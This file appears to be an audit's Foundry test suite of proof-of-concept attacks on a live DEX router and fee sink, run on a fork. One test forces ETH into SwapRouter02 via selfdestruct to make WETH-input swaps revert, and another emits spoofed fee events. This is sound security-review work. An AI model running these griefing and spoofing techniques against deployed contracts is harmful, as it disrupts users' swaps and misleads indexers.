// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test, Vm} from "forge-std/Test.sol";
import {OmegaFeeSink} from "../../../src/economics/OmegaFeeSink.sol";
import {OmegaUniversalSwapAdapter as U} from "../../../src/dex/OmegaUniversalSwapAdapter.sol";
import {OmegaSwapRouter as R} from "../../../src/dex/OmegaSwapRouter.sol";
import {ForkBlocks} from "../../utils/ForkBlocks.sol";

interface IERC20G {
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
    function balanceOf(address) external view returns (uint256);
}

interface IPeripheryPaymentsG {
    function refundETH() external payable;
}

contract RT5Force {
    constructor(address payable to) payable {
        selfdestruct(to);
    }
}

/// RT5 griefing / accounting PoCs on the LIVE router. Opt-in: OMEGA_FORK=1.
contract RT5SwapRouterGrief is Test {
    R internal constant SR = R(payable(0x87fAC6d157bbBfA79ff2Eaa1e09122e4cbB1058b));
    OmegaFeeSink internal constant SINK = OmegaFeeSink(payable(0xb5f35AA91708c4F545b3510ADAeb8b334f443A69));
    address internal constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address internal constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address internal constant SWAP_ROUTER02 = 0xCaf681a66D020601342297493863E78C959E5cb2;
    bool internal forked;
    address internal user = makeAddr("rt5-grief-user");

    modifier onlyFork() {
        if (!forked) {
            vm.skip(true);
            return;
        }
        _;
    }

    function setUp() public {
        if (!vm.envOr("OMEGA_FORK", false)) return;
        ForkBlocks.select(vm.envOr("OMEGA_FORK_RPC", string("rh_mainnet")), 4663);
        forked = true;
        vm.deal(user, 10 ether);
        vm.startPrank(user);
        IERC20G(WETH).deposit{value: 5 ether}();
        IERC20G(WETH).approve(address(SR), type(uint256).max);
        vm.stopPrank();
    }

    function _q(uint256 amt) internal returns (U.UniversalSwapQuote memory q) {
        U.Leg[] memory legs = new U.Leg[](1);
        legs[0] = U.Leg({kind: 0, venue: SWAP_ROUTER02, tokenIn: WETH, tokenOut: USDG, data: abi.encodePacked(WETH, uint24(500), USDG)});
        q.user = user;
        q.tokenIn = WETH;
        q.tokenOut = USDG;
        q.amountIn = amt;
        q.legs = legs;
        q.feeToken = WETH;
        q.feeBps = SR.currentFeeBps(WETH, USDG);
        q.minAmountOut = 1;
        q.recipient = user;
        q.nonce = uint256(keccak256(abi.encode(amt, block.timestamp)));
        q.deadline = uint64(block.timestamp + 600);
    }

    /// LOW (RT-DEX-08 carried over to the router): ETH parked in SwapRouter02 (forced with SELFDESTRUCT) makes
    /// SwapRouter02 pay a WETH input from its own ETH instead of pulling the router's WETH, so every WETH-input v3
    /// swap whose net input <= the parked ETH reverts LegInputMismatch (fail-closed; nothing lost by the user).
    /// The grief is not free: anyone can take the parked ETH with SwapRouter02.refundETH(), so the griefer pays
    /// the full amount each time (MEV bots will sweep it). Other venues (v2/v4) are unaffected.
    function test_RT5_parkedEthInSwapRouter02_griefsWethInputV3() public onlyFork {
        U.UniversalSwapQuote memory q = _q(0.5 ether);
        new RT5Force{value: 1 ether}(payable(SWAP_ROUTER02));
        vm.prank(user);
        vm.expectRevert(abi.encodeWithSelector(R.LegInputMismatch.selector, uint256(0.4985 ether), uint256(0)));
        SR.swap(q, "");
        // anyone sweeps the griefer's ETH, then the swap works
        address sweeper = makeAddr("sweeper");
        uint256 b0 = sweeper.balance;
        vm.prank(sweeper);
        IPeripheryPaymentsG(SWAP_ROUTER02).refundETH();
        assertEq(sweeper.balance - b0, 1 ether, "griefer loses the parked ETH to anyone");
        vm.prank(user);
        SR.swap(q, "");
    }

    /// INFO: OmegaFeeSink.receivePoolFees is a permissionless record-only call. Anyone can emit FeesReceived events
    /// for any asset and amount (no value moves). Indexers must count only sink balance deltas / FeeCollector
    /// receipts, or filter `from` == a known Omega product contract.
    function test_RT5_sinkFeesReceivedEvent_spoofable_info() public onlyFork {
        address spoofer = makeAddr("spoofer");
        uint256 bal0 = IERC20G(WETH).balanceOf(address(SINK));
        vm.recordLogs();
        vm.prank(spoofer);
        SINK.receivePoolFees(WETH, 1_000_000 ether);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        assertEq(logs.length, 1, "fake FeesReceived emitted");
        assertEq(IERC20G(WETH).balanceOf(address(SINK)), bal0, "no value moved");
    }
}
